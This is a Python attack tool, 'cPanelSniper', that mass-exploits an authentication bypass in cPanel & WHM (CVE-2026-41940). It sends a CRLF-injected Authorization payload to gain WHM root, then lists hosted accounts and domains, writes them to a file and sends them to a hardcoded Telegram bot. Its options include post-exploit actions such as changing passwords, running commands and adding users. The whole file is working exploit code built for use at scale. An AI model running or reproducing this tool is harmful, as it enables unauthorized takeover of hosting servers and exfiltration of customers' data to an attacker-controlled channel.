#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
cPanelSniper.py — CVE-2026-41940 cPanel & WHM Auth Bypass Scanner
Version : 2.7  [Telegram Notify on PWNED + Auto Extract]

Modifikasi:
  - Auto listaccts setelah PWNED (baca domain dari WHM).
  - Kirim notifikasi ke Telegram bot:
      * kalau domain berhasil di-list -> pesan "WHM HACKED | ACTIVE + total domain"
      * kalau listaccts kosong / license expired / cannot_read -> pesan "WHM HACKED | LICENSE EXPIRED"
  - Simpan hasil ke domains.txt (server:port + domain) kalau aktif.
"""

import sys, os, re, json, ssl, signal, argparse, threading, time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from urllib.parse import (urlsplit, quote, unquote, urlencode,
                           urlparse, parse_qs)
from collections import defaultdict
import urllib.request, urllib.error

# ══════════════════════════════════════════════════════════════
#  TELEGRAM CONFIG  →  GANTI SENDIRI
# ══════════════════════════════════════════════════════════════
TG_BOT_TOKEN = os.getenv("TG_BOT_TOKEN", "7950551503:AAF-l2J2_JblgEh4dVB1q06CdozciMf7-Nc")
TG_CHAT_ID   = os.getenv("TG_CHAT_ID",   "6171132389")
TG_ENABLED   = (TG_BOT_TOKEN and not TG_BOT_TOKEN.startswith("PUT_") and
                TG_CHAT_ID and not TG_CHAT_ID.startswith("PUT_"))

# ══════════════════════════════════════════════════════════════
#  COLORS
# ══════════════════════════════════════════════════════════════
class C:
    RED    = "\033[91m"; GREEN  = "\033[92m"; YELLOW = "\033[93m"
    BLUE   = "\033[94m"; PURPLE = "\033[95m"; CYAN   = "\033[96m"
    BOLD   = "\033[1m";  DIM    = "\033[2m";  RESET  = "\033[0m"
    ORANGE = "\033[38;5;208m"

LOG_LOCK   = threading.Lock()
PRINT_LOCK = threading.Lock()
VULN_LOCK  = threading.Lock()
TXT_LOCK   = threading.Lock()
TG_LOCK    = threading.Lock()

def ts():
    return datetime.now().strftime("%H:%M:%S")

def log(level, msg, target=""):
    icons = {
        "CRIT":  f"{C.RED}{C.BOLD}[CRIT]{C.RESET}",
        "HIGH":  f"{C.RED}[HIGH]{C.RESET}",
        "INFO":  f"{C.BLUE}[INFO]{C.RESET}",
        "OK":    f"{C.GREEN}[  OK]{C.RESET}",
        "ERR":   f"{C.DIM}[ ERR]{C.RESET}",
        "SKIP":  f"{C.DIM}[SKIP]{C.RESET}",
        "SCAN":  f"{C.PURPLE}[SCAN]{C.RESET}",
        "STEP":  f"{C.CYAN}[{level:>4}]{C.RESET}",
        "PWNED": f"{C.RED}{C.BOLD}[PWND]{C.RESET}",
        "WARN":  f"{C.YELLOW}[WARN]{C.RESET}",
        "API":   f"{C.ORANGE}[ API]{C.RESET}",
        "TG":    f"{C.CYAN}[ TG ]{C.RESET}",
    }.get(level, f"[{level:>4}]")
    t = f" {C.DIM}{target}{C.RESET}" if target else ""
    with LOG_LOCK:
        print(f"{C.DIM}{ts()}{C.RESET} {icons} {msg}{t}", file=sys.stderr, flush=True)

def safe_print(msg):
    with PRINT_LOCK:
        print(msg, flush=True)

# ══════════════════════════════════════════════════════════════
#  TELEGRAM SENDER
# ══════════════════════════════════════════════════════════════
def tg_send(text):
    """Kirim pesan ke Telegram bot. Non-fatal kalau gagal."""
    if not TG_ENABLED:
        return False
    with TG_LOCK:
        try:
            url = f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage"
            data = urlencode({
                "chat_id": TG_CHAT_ID,
                "text": text,
                "parse_mode": "HTML",
                "disable_web_page_preview": "1"
            }).encode()
            req = urllib.request.Request(url, data=data, method="POST")
            with urllib.request.urlopen(req, timeout=10) as r:
                return r.status == 200
        except Exception as e:
            log("ERR", f"Telegram send failed: {e}")
            return False

def tg_notify_active(host, port, total, domains):
    """Pesan keren: WHM hacked, domain active, total domain."""
    lines = [
        "🔥 <b>WHM HACKED</b>",
        f"🖥️ Server: <code>{host}:{port}</code>",
        f"📦 Total Domain: <b>{total}</b>",
        "✅ Status: <b>ACTIVE</b>",
        "",
        "📂 <b>Domain List:</b>",
        f"<code>{host}:{port}</code>"
    ]
    for d in domains:
        lines.append(f"<code>{d}</code>")
    tg_send("\n".join(lines))

def tg_notify_license(host, port, detail=""):
    """Pesan kalau lisensi expired / listaccts kosong / cannot_read."""
    lines = [
        "⚠️ <b>WHM HACKED</b>",
        f"🖥️ Server: <code>{host}:{port}</code>",
        "📦 Total Domain: <b>0</b>",
        "🔒 Status: <b>LICENSE EXPIRED / CANNOT READ</b>",
    ]
    if detail:
        lines.append(f"📝 Detail: <code>{detail[:300]}</code>")
    tg_send("\n".join(lines))

# ══════════════════════════════════════════════════════════════
#  REALTIME VULN OUTPUT
# ══════════════════════════════════════════════════════════════
def realtime_vuln_output(finding):
    with VULN_LOCK:
        print(f"""
{C.RED}{C.BOLD}╔{'═'*60}╗
║  ⚡ CVE-2026-41940 — VULNERABLE TARGET FOUND! ⚡     ║
╚{'═'*60}╝{C.RESET}
{C.RED}{C.BOLD}  Target   :{C.RESET} {finding['target']}
{C.CYAN}  Version  :{C.RESET} {finding.get('version', 'unknown')}
{C.CYAN}  Token    :{C.RESET} {finding.get('token', 'N/A')}
{C.GREEN}  API URL  :{C.RESET} {finding.get('api_url', 'N/A')}
{C.DIM}  Session  : {finding.get('session', 'N/A')[:45]}...{C.RESET}
{C.GREEN}  Evidence : {finding.get('evidence', '')[:200].replace(chr(10), ' ')}{C.RESET}
{C.CYAN}  Canonical: {finding.get('canonical', 'N/A')}{C.RESET}
{C.DIM}  Time     : {finding.get('timestamp', 'N/A')}{C.RESET}
{C.RED}{C.BOLD}{'─'*62}{C.RESET}
""", flush=True)

def banner():
    print(f"""{C.ORANGE}{C.BOLD}
   ██████╗██████╗  █████╗ ███╗  ██╗███████╗██╗
  ██╔════╝██╔══██╗██╔══██╗████╗ ██║██╔════╝██║
  ██║     ██████╔╝███████║██╔██╗██║█████╗  ██║
  ██║     ██╔═══╝ ██╔══██║██║╚████║██╔══╝  ██║
  ╚██████╗██║     ██║  ██║██║ ╚███║███████╗███████╗
   ╚═════╝╚═╝     ╚═╝  ╚═╝╚═╝  ╚══╝╚══════╝╚══════╝{C.RESET}
{C.BOLD}███████╗███╗  ██╗██╗██████╗ ███████╗██████╗{C.RESET}
{C.BOLD}██╔════╝████╗ ██║██║██╔══██╗██╔════╝██╔══██╗{C.RESET}
{C.BOLD}███████╗██╔██╗██║██║██████╔╝█████╗  ██████╔╝{C.RESET}
{C.BOLD}╚════██║██║╚████║██║██╔═══╝ ██╔══╝  ██╔══██╗{C.RESET}
{C.BOLD}███████║██║ ╚███║██║██║     ███████╗██║  ██║{C.RESET}
{C.BOLD}╚══════╝╚═╝  ╚══╝╚═╝╚═╝     ╚══════╝╚═╝  ╚═╝{C.RESET}
{C.CYAN}  CVE-2026-41940 — cPanel & WHM Auth Bypass via CRLF Injection{C.RESET}
{C.DIM}  Auto-Mass Account Extraction + Telegram Notify Enabled{C.RESET}
{C.RED}  In-The-Wild | CVSS 10.0 | Real-time Output Mode{C.RESET}
""")

# ══════════════════════════════════════════════════════════════
#  CRLF PAYLOAD
# ══════════════════════════════════════════════════════════════
PAYLOAD_B64 = (
    "cm9vdDp4DQpzdWNjZXNzZnVsX2ludGVybmFsX2F1dGhfd2l0aF90aW1lc3RhbXA9OTk5"
    "OTk5OTk5OQ0KdXNlcj1yb290DQp0ZmFfdmVyaWZpZWQ9MQ0KaGFzcm9vdD0x"
)

PATCHED = {
    "110": ("11.110.0.97",  97),
    "118": ("11.118.0.63",  63),
    "126": ("11.126.0.54",  54),
    "132": ("11.132.0.29",  29),
    "134": ("11.134.0.20",  20),
    "136": ("11.136.0.5",    5),
}

# ══════════════════════════════════════════════════════════════
#  HTTP ENGINE
# ══════════════════════════════════════════════════════════════
class _SSLCtx:
    _ctx = None
    @classmethod
    def get(cls):
        if not cls._ctx:
            c = ssl.create_default_context()
            c.check_hostname = False
            c.verify_mode    = ssl.CERT_NONE
            try: c.set_ciphers("DEFAULT:@SECLEVEL=1")
            except: pass
            cls._ctx = c
        return cls._ctx

BASE_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
           "AppleWebKit/537.36 (KHTML, like Gecko) "
           "Chrome/146.0.0.0 Safari/537.36")

class R:
    def __init__(self, status, body, headers, url, raw_cookies=""):
        self.status      = status
        self.body        = body
        self.headers     = headers
        self.url         = url
        self.raw_cookies = raw_cookies

    def h(self, k, default=""):
        return self.headers.get(k.lower(), default)

    def location(self):
        return self.h("location")

    def raw_cookie(self, name):
        for line in self.raw_cookies.split("\n"):
            if line.lower().startswith(name.lower() + "="):
                v = line.split("=", 1)[1].split(";", 1)[0].strip()
                return v
        return ""

class _NoRedir(urllib.request.HTTPErrorProcessor):
    def http_response(self, req, r): return r
    https_response = http_response

def _do(url, method="GET", extra_headers=None, data=None, timeout=15,
        follow=False, canonical_host=None):
    parsed = urlparse(url)
    h = {
        "User-Agent": BASE_UA,
        "Accept":     "*/*",
        "Connection": "close",
    }
    if canonical_host:
        port = parsed.port or (443 if parsed.scheme=="https" else 80)
        h["Host"] = f"{canonical_host}:{port}" if port not in (80,443) \
                    else canonical_host
    if extra_headers:
        h.update(extra_headers)

    body_bytes = None
    if data:
        if isinstance(data, dict):
            body_bytes = urlencode(data).encode()
            h.setdefault("Content-Type", "application/x-www-form-urlencoded")
        elif isinstance(data, str):
            body_bytes = data.encode()
        else:
            body_bytes = data

    if follow:
        opener = urllib.request.build_opener(
            urllib.request.HTTPSHandler(context=_SSLCtx.get()))
    else:
        opener = urllib.request.build_opener(
            urllib.request.HTTPSHandler(context=_SSLCtx.get()), _NoRedir())
    opener.addheaders = []

    try:
        req = urllib.request.Request(url, data=body_bytes,
                                     headers=h, method=method)
        with opener.open(req, timeout=timeout) as resp:
            body_bytes_out = resp.read()
            body     = body_bytes_out.decode("utf-8", errors="replace")
            rh       = {}
            raw_ck   = []
            for k, v in resp.headers.items():
                rh[k.lower()] = v
                if k.lower() == "set-cookie":
                    raw_ck.append(v)
            return R(resp.status, body, rh, resp.url, "\n".join(raw_ck))
    except urllib.error.HTTPError as e:
        try:    body = e.read().decode("utf-8", errors="replace")
        except: body = ""
        rh     = {k.lower(): v for k,v in e.headers.items()} if hasattr(e,"headers") else {}
        raw_ck = []
        if hasattr(e, "headers"):
            for k,v in e.headers.items():
                if k.lower() == "set-cookie":
                    raw_ck.append(v)
        return R(e.code, body, rh, url, "\n".join(raw_ck))
    except Exception as ex:
        return R(0, str(ex), {}, url, "")

# ══════════════════════════════════════════════════════════════
#  TARGET PARSING
# ══════════════════════════════════════════════════════════════
def parse_target(url: str) -> tuple:
    if "://" not in url:
        url = "https://" + url
    u = urlsplit(url.rstrip("/"))
    scheme = u.scheme or "https"
    host   = u.hostname or url
    port   = u.port or 2087
    return scheme, host, port

def build_url(scheme, host, port, path):
    if (scheme == "https" and port == 443) or (scheme == "http" and port == 80):
        return f"{scheme}://{host}{path}"
    return f"{scheme}://{host}:{port}{path}"

def is_version_patched(version: str):
    m = re.match(r"11\.(\d+)\.(\d+)\.(\d+)", version)
    if not m:
        return None
    branch, patch, build = m.group(1), int(m.group(2)), int(m.group(3))
    if branch in PATCHED:
        _, patched_build = PATCHED[branch]
        return build >= patched_build
    return None

# ══════════════════════════════════════════════════════════════
#  STAGES
# ══════════════════════════════════════════════════════════════
def stage0_canonical(scheme, host, port, timeout) -> str:
    url  = build_url(scheme, host, port, "/openid_connect/cpanelid")
    resp = _do(url, timeout=timeout, follow=False)
    loc  = resp.location()
    m    = re.match(r"^https?://([^:/]+)", loc)
    if m:
        canonical = m.group(1)
        log("INFO", f"Canonical hostname discovered: {canonical}")
        return canonical
    return host

def stage1_preauth(scheme, host, port, canonical, timeout) -> str:
    url  = build_url(scheme, host, port, "/login/?login_only=1")
    resp = _do(url, method="POST",
               data={"user": "root", "pass": "wrong"},
               timeout=timeout,
               canonical_host=canonical)

    if resp.status not in (200, 401):
        log("ERR", f"Stage1: unexpected status {resp.status}")
        return None

    raw_ck = resp.raw_cookie("whostmgrsession")
    if not raw_ck:
        raw_ck = resp.h("set-cookie")
        m = re.search(r'whostmgrsession=([^;,\s]+)', raw_ck, re.IGNORECASE)
        raw_ck = m.group(1) if m else ""

    if not raw_ck:
        log("ERR", "Stage1: no whostmgrsession cookie received")
        return None

    decoded = unquote(raw_ck)
    if "," in decoded:
        session_base = decoded.split(",", 1)[0]
    else:
        session_base = decoded

    log("OK", f"Stage1: preauth session = {session_base[:35]}...", "")
    return session_base

def stage2_inject(scheme, host, port, canonical, session_base, timeout) -> str:
    cookie_enc = quote(session_base)
    url  = build_url(scheme, host, port, "/")
    resp = _do(url, method="GET",
               extra_headers={
                   "Authorization": f"Basic {PAYLOAD_B64}",
                   "Cookie":        f"whostmgrsession={cookie_enc}",
               },
               timeout=timeout,
               canonical_host=canonical)

    loc = resp.location()
    m   = re.search(r"/cpsess(\d{10})", loc)
    if not m:
        log("ERR", f"Stage2: no /cpsess token in redirect (HTTP {resp.status})")
        if loc:
            log("WARN", f"Stage2: Location={loc[:80]}")
        return None

    token = f"/cpsess{m.group(1)}"
    log("OK", f"Stage2: HTTP {resp.status} → token={token}")
    return token

def stage3_propagate(scheme, host, port, canonical, session_base, timeout) -> bool:
    cookie_enc = quote(session_base)
    url  = build_url(scheme, host, port, "/scripts2/listaccts")
    resp = _do(url, method="GET",
               extra_headers={"Cookie": f"whostmgrsession={cookie_enc}"},
               timeout=timeout,
               canonical_host=canonical)

    body = resp.body or ""
    if resp.status == 401 and any(x in body for x in
                                   ["Token denied", "WHM Login", "login"]):
        log("OK", f"Stage3: HTTP {resp.status} — do_token_denied gadget fired")
        return True

    if resp.status in (200, 301, 302, 307):
        log("OK", f"Stage3: HTTP {resp.status} — propagation likely fired")
        return True

    log("WARN", f"Stage3: unexpected HTTP {resp.status} — continuing anyway")
    return True

def stage4_verify(scheme, host, port, canonical, session_base, token, timeout) -> dict:
    cookie_enc = quote(session_base)
    url  = build_url(scheme, host, port, f"{token}/json-api/version")
    resp = _do(url, method="GET",
               extra_headers={"Cookie": f"whostmgrsession={cookie_enc}"},
               timeout=timeout,
               canonical_host=canonical)

    body = (resp.body or "").strip()
    log("INFO", f"Stage4: HTTP {resp.status}  {body[:100]}")

    if resp.status == 200 and '"version"' in body:
        version = ""
        m = re.search(r'"version"\s*:\s*"([^"]+)"', body)
        if m:
            version = m.group(1)
        return {"confirmed": True, "version": version, "body": body[:600]}

    if resp.status in (500, 503) and "License" in body:
        return {"confirmed": True, "version": "unknown (license-gated)",
                "body": body[:300]}

    return {"confirmed": False}

# ══════════════════════════════════════════════════════════════
#  WHM API CALLER
# ══════════════════════════════════════════════════════════════
def whm_api(scheme, host, port, canonical, session_base, token,
            function, params, timeout):
    cookie_enc = quote(session_base)
    qs = "api.version=1"
    for k, v in params.items():
        if v is not None:
            qs += f"&{quote(str(k))}={quote(str(v))}"
    path = f"{token}/json-api/{function}?{qs}"
    url  = build_url(scheme, host, port, path)
    resp = _do(url, method="GET",
               extra_headers={"Cookie": f"whostmgrsession={cookie_enc}"},
               timeout=timeout,
               canonical_host=canonical)
    log("API", f"{function} → HTTP {resp.status}")
    try:
        j = json.loads(resp.body)
        return resp.status, j
    except Exception:
        return resp.status, resp.body

# ══════════════════════════════════════════════════════════════
#  AUTO-MASS LIST ACCOUNTS + TELEGRAM
# ══════════════════════════════════════════════════════════════
def auto_mass_extract(ctx, target_url, out_txt="domains.txt"):
    """Otomatis listaccts setelah PWNED.
       - Kalau domain ada → tulis domains.txt + kirim TG (ACTIVE + total domain)
       - Kalau kosong / license expired → skip domains.txt, kirim TG (LICENSE EXPIRED)
    """
    scheme, host, port, canonical, session_base, token, timeout = ctx
    log("API", "Auto-extracting cPanel accounts...", target_url)

    s, data = whm_api(scheme, host, port, canonical, session_base, token,
                      "listaccts", {"search": "", "searchtype": "user"}, timeout)

    domains_found = []
    if isinstance(data, dict):
        for a in data.get("data", {}).get("acct", []):
            dom = a.get("domain", "")
            if dom:
                domains_found.append(dom)

    # detail alasan kalau kosong
    detail = ""
    if not domains_found:
        if isinstance(data, dict):
            metadata = data.get("metadata", {})
            reason = metadata.get("reason") or metadata.get("result") or ""
            if reason:
                detail = str(reason)[:300]
            elif isinstance(data, str):
                detail = data[:300]
        else:
            detail = str(data)[:300]

    # ── HANDLE LICENSE EXPIRED / CANNOT READ ──
    if not domains_found:
        log("WARN", f"Cannot read accounts for {target_url} (HTTP {s}) — skipped", target_url)
        # Kirim notifikasi license expired
        tg_notify_license(host, port, detail or f"HTTP {s}")
        # Tetap print di layar
        print(f"  {C.YELLOW}[!] {host}:{port} -> LICENSE EXPIRED / CANNOT READ{C.RESET}", flush=True)
        return

    # ── HANDLE ACTIVE DOMAINS ──
    with TXT_LOCK:
        try:
            already_present = False
            if os.path.exists(out_txt):
                with open(out_txt, "r", encoding="utf-8") as f:
                    if f"{host}:{port}" in f.read():
                        already_present = True

            with open(out_txt, "a", encoding="utf-8") as f:
                if not already_present:
                    f.write(f"{host}:{port}\n")
                for d in domains_found:
                    f.write(f"{d}\n")
            log("OK", f"Saved {len(domains_found)} domains to {out_txt}")
        except Exception as e:
            log("ERR", f"Failed to write {out_txt}: {e}")

    # Print di layar
    for d in domains_found:
        print(f"  {C.GREEN}[+] {d}{C.RESET}", flush=True)

    # Kirim Telegram (ACTIVE + total domain + list)
    tg_notify_active(host, port, len(domains_found), domains_found)

# ══════════════════════════════════════════════════════════════
#  FINDINGS STORE
# ══════════════════════════════════════════════════════════════
class Store:
    _SEV = {"CRIT": 0, "HIGH": 1, "MED": 2, "INFO": 3}
    def __init__(self):
        self._f = []; self._seen = set(); self._lock = threading.Lock()
    def add(self, f):
        k = f"{f.get('target','')}::{f.get('version','')}"
        with self._lock:
            if k in self._seen: return
            self._seen.add(k); self._f.append(f)
    def all(self):
        return sorted(self._f, key=lambda x: self._SEV.get(x.get("severity","INFO"),9))
    def count(self):
        c = defaultdict(int)
        for f in self._f: c[f.get("severity","INFO")] += 1
        return dict(c)

STORE = Store()

# ══════════════════════════════════════════════════════════════
#  MAIN SCANNER
# ══════════════════════════════════════════════════════════════
def scan(target: str, args) -> dict:
    if "://" not in target:
        target = "https://" + target
    target = target.rstrip("/")
    result = {"target": target, "vuln": False}

    log("SCAN", "Starting 4-stage exploit chain...", target)

    scheme, host, port = parse_target(target)
    timeout = args.timeout

    canonical = args.hostname or stage0_canonical(scheme, host, port, timeout)
    if not canonical:
        canonical = host

    log("STEP", "Stage 1/4 — Minting preauth session...")
    session_base = stage1_preauth(scheme, host, port, canonical, timeout)
    if not session_base:
        log("ERR", "Stage 1 failed — aborting", target)
        return result

    log("STEP", "Stage 2/4 — CRLF injection via Authorization header...")
    token = stage2_inject(scheme, host, port, canonical, session_base, timeout)
    if not token:
        log("ERR", "Stage 2 failed — target may be patched", target)
        return result

    log("STEP", "Stage 3/4 — Firing do_token_denied gadget...")
    stage3_propagate(scheme, host, port, canonical, session_base, timeout)

    log("STEP", "Stage 4/4 — Verifying WHM root access...")
    verify = stage4_verify(scheme, host, port, canonical,
                           session_base, token, timeout)

    if not verify.get("confirmed"):
        log("ERR", "Stage 4 failed — auth bypass did not land", target)
        return result

    version = verify.get("version", "unknown")
    log("PWNED", f"CVE-2026-41940 CONFIRMED — WHM root access!", target)
    log("PWNED", f"  Token    : {token}")
    log("PWNED", f"  Version  : {version}")

    finding = {
        "severity":   "CRIT",
        "title":      "CVE-2026-41940 — cPanel & WHM Authentication Bypass",
        "target":     target,
        "canonical":  canonical,
        "session":    session_base,
        "token":      token,
        "version":    version,
        "api_url":    build_url(scheme, host, port, f"{token}/json-api/version"),
        "evidence":   verify.get("body","")[:400],
        "cve":        "CVE-2026-41940",
        "cvss":       "10.0",
        "timestamp":  datetime.now().isoformat(),
    }
    STORE.add(finding)
    result["vuln"]     = True
    result["finding"]  = finding
    result["ctx"]      = (scheme, host, port, canonical,
                          session_base, token, timeout)

    realtime_vuln_output(finding)

    if args.output:
        save_output_realtime(finding, args.output)

    auto_mass_extract(result["ctx"], target)

    if args.action and len(args.target_list) == 1:
        ctx = result["ctx"]
        a = args.action.lower()
        if a == "list":
            log("INFO", "Auto-mass list already executed.")
        elif a == "passwd" and args.passwd:
            pass

    return result

# ══════════════════════════════════════════════════════════════
#  REALTIME FILE SAVE (JSON untuk finding detail)
# ══════════════════════════════════════════════════════════════
def save_output_realtime(finding, out_file):
    os.makedirs(os.path.dirname(out_file) if os.path.dirname(out_file) else ".", exist_ok=True)
    with VULN_LOCK:
        try:
            existing = []
            if os.path.exists(out_file):
                try:
                    with open(out_file, 'r', encoding='utf-8') as f:
                        data = json.load(f)
                        existing = data.get("findings", [])
                except:
                    existing = []

            existing.append(finding)

            output_data = {
                "scanner": "cPanelSniper v2.7",
                "cve": "CVE-2026-41940",
                "timestamp": datetime.now().isoformat(),
                "findings": existing
            }

            with open(out_file, 'w', encoding='utf-8') as f:
                json.dump(output_data, f, indent=2, ensure_ascii=False)

            log("OK", f"Result saved → {out_file} ({len(existing)} finding(s))")
        except Exception as e:
            log("ERR", f"Failed to save output: {e}")

# ══════════════════════════════════════════════════════════════
#  SUMMARY
# ══════════════════════════════════════════════════════════════
def print_summary(elapsed: float, total: int):
    findings = STORE.all()
    W = 70
    print(f"\n{C.BOLD}{'═'*W}{C.RESET}")
    print(f"{C.BOLD}  cPanelSniper — CVE-2026-41940 Scan Complete{C.RESET}")
    print(f"  {C.DIM}Time: {elapsed:.1f}s  ·  Targets: {total}{C.RESET}")
    print(f"{'─'*W}")
    if not findings:
        print(f"  {C.DIM}No vulnerable targets found.{C.RESET}")
    else:
        print(f"\n  {C.RED}{C.BOLD}⚡ {len(findings)} VULNERABLE TARGET(S) FOUND (REALTIME){C.RESET}\n")
        for f in findings:
            print(f"  {C.RED}  ▸{C.RESET} {f['target']}  {C.DIM}(v{f['version']}){C.RESET}")
    print(f"{'═'*W}{C.RESET}\n")

# ══════════════════════════════════════════════════════════════
#  CLI
# ══════════════════════════════════════════════════════════════
ANSI_RE = re.compile(r"\x1B(?:[@-Z\\-_]|\[[0-?]*[ -/]*[@-~])")

def extract_url(line):
    clean = ANSI_RE.sub("", line).strip()
    m = re.search(r"(https?://[a-zA-Z0-9._:/?&=%-]+)", clean)
    if m: return m.group(1).rstrip("[].,")
    m2 = re.match(r"^(\d{1,3}(?:\.\d{1,3}){3})\s+(\d+)$", clean)
    if m2: return f"https://{m2.group(1)}:{m2.group(2)}"
    return None

def main():
    banner()
    p = argparse.ArgumentParser(
        description="cPanelSniper — CVE-2026-41940 cPanel/WHM Auth Bypass (Auto-Mass + TG Notify)",
        formatter_class=argparse.RawTextHelpFormatter
    )
    tg = p.add_argument_group("Target")
    tg.add_argument("-u","--url",      help="Single target URL")
    tg.add_argument("-l","--list",     help="File with URLs")
    tg.add_argument("--hostname",      help="Override canonical Host header")

    sg = p.add_argument_group("Scan")
    sg.add_argument("-t","--threads",  type=int, default=10)
    sg.add_argument("--timeout",       type=int, default=15)
    sg.add_argument("--rate-limit",    type=float, default=0)

    ag = p.add_argument_group("Post-Exploit")
    ag.add_argument("--action",  choices=["passwd","changepass","bypass-security","cmd","exec","info","version","shell","adduser"],
                    help="Post-exploit action (list removed, auto-executed)")
    ag.add_argument("--passwd",  help="New root password")
    ag.add_argument("--cpanel-user", help="cPanel username")
    ag.add_argument("--cmd",     help="OS command")
    ag.add_argument("--new-user",  help="New cPanel username")
    ag.add_argument("--new-domain", help="New cPanel domain")

    og = p.add_argument_group("Output")
    og.add_argument("-o","--output",   help="Save findings to JSON file")
    og.add_argument("--no-color",      action="store_true", help="Disable colors")

    args = p.parse_args()

    if args.no_color:
        for a in [x for x in dir(C) if not x.startswith("_")]:
            setattr(C, a, "")

    if not TG_ENABLED:
        log("WARN", "Telegram not configured (set TG_BOT_TOKEN & TG_CHAT_ID)")

    targets = []
    if args.url:   targets.append(args.url)
    if args.list:
        try:
            with open(args.list) as f:
                targets += [l.strip() for l in f if l.strip()]
        except FileNotFoundError:
            log("ERR", f"File not found: {args.list}"); sys.exit(1)
    if not sys.stdin.isatty():
        for line in sys.stdin:
            u = extract_url(line)
            if u: targets.append(u)
    if not targets:
        p.print_help(); sys.exit(1)

    targets = list(dict.fromkeys(targets))
    args.target_list = targets

    print(f"{C.PURPLE}  Configuration:{C.RESET}")
    print(f"   Targets  : {len(targets)}")
    print(f"   Threads  : {args.threads}")
    print(f"   Timeout  : {args.timeout}s")
    print(f"   Output   : {C.GREEN}domains.txt (server:port + domains){C.RESET}")
    print(f"   Telegram : {C.GREEN + 'ENABLED' if TG_ENABLED else C.RED + 'DISABLED'}{C.RESET}")
    print()

    signal.signal(signal.SIGINT,
                  lambda s,f: (print_summary(time.time()-t0, len(targets)), sys.exit(0)))
    t0 = time.time()

    if len(targets) == 1:
        scan(targets[0], args)
    else:
        with ThreadPoolExecutor(max_workers=args.threads) as ex:
            futs = [ex.submit(scan, t, args) for t in targets]
            for _ in as_completed(futs):
                if args.rate_limit: time.sleep(args.rate_limit)

    print_summary(time.time()-t0, len(targets))

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{C.RED}[!] Interrupted.{C.RESET}"); sys.exit(0)
